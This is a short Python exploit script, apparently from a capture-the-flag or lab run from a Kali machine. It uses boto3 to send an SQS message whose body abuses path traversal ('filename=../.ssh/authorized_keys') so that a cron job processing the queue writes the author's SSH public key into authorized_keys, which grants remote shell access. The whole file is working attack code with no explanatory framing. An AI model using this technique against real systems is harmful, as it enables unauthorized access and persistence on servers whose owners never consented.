import boto3

# Use the profile you already configured. No keys in this file.
session = boto3.Session(profile_name="web")
sqs = session.client("sqs", region_name="us-east-1")

QUEUE_URL = "https://sqs.us-east-1.amazonaws.com/461451174369/reports"

# Read your SSH public key (as kali user)
with open("/home/kali/.ssh/gregor_key.pub", "r") as f:
    PUBLIC_KEY = f.read().strip()

# The cron script expects plain text: filename=..., content=...
MESSAGE_BODY = f"filename=../.ssh/authorized_keys, content={PUBLIC_KEY}"

response = sqs.send_message(
    QueueUrl=QUEUE_URL,
    MessageBody=MESSAGE_BODY,
)

print("Message sent. MessageId:", response["MessageId"])
